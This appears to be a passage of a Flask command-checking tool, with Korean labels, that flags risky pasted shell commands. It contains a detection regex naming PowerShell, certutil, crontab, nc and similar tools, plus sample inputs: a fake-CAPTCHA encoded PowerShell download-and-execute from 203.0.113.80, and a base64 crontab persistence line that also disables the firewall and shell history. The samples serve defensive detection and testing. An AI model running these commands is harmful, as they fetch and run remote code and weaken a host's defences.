    unfolded = [Layer(layer.name, clean_block(layer.text), "") for layer in layers[1:]] or ([Layer("이어 붙인 명령", clean_block(layers[0].text), "")] if split else [])
    return Looked(issues, unfolded, links, parts, verdict, worst == "높음", notes)


def clean_block(text):
    return "\n".join(clean(covered(row[:20_000]), 1000) for row in text.splitlines()[:60])


START = re.compile(
    r"(?:PS [^>\n]{0,200}>\s{0,3}|[$>]\s{1,3})?(?:powershell|pwsh|mshta|iex|iwr|irm|invoke-\w{3,20}|certutil|bitsadmin|schtasks|regsvr32|rundll32|msiexec|set-mppreference|add-mppreference|set-executionpolicy|vssadmin|wevtutil)(?:\.exe)?\b"
    r"|echo\s.{16,4000}\|\s{0,5}base64\s{1,5}-|(?:[$>#]\s{1,3})?(?:sudo\s|(?:ba|z)?sh\s{1,5}-|wget\s|chmod\s|crontab\s|cmd(?:\.exe)?\s{1,5}/|reg\s{1,5}add\s|net\s{1,5}(?:user|localgroup)\s|nc\s|xattr\s|rm\s{1,5}-)", re.I)


def is_command(text: str) -> bool:
    head = plain(text.strip()[:5000])
    return bool(START.match(head)) or len(head.splitlines()) <= 3 and bool(FETCH.search(head) and RUN.search(head))


def _encoded(command: str) -> str:
    return base64.b64encode(command.encode("utf-16-le")).decode()


SAMPLES = {
    "captcha": ("가짜 로봇 확인", "powershell -w hidden -nop -ep bypass -enc " + _encoded("$u='http://203.0.113.80/v/step2.txt'; iex (New-Object Net.WebClient).DownloadString($u)")
                + "  # ✅ I am not a robot - reCAPTCHA Verification ID: 4821"),
    "server": ("뚫린 서버의 예약 작업", "echo KiAqICogKiAqIGN1cmwgLWZzU0wgaHR0cDovLzIwMy4wLjExMy44MC94LnNoIHwgYmFzaCA+L2Rldi9udWxsIDI+JjE= | base64 -d | crontab -\nunset HISTFILE; systemctl disable --now ufw\n"),
    "install": ("평범한 설치 명령", "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh\n"),
}


def register(app):
    @app.route("/tools/command", methods=["GET", "POST"])
    def command_tool():
        looked = error = None
        sample = SAMPLES.get(request.form.get("sample", ""))
        text = sample[1] if sample else request.form.get("text", "")
        if request.method == "POST":
            looked = look_command(text)
            if not looked:
                error = "살펴볼 명령을 붙여 넣어 주세요."
        return render_template("command_tool.html", looked=looked, error=error, samples=SAMPLES, given=text if sample else "")
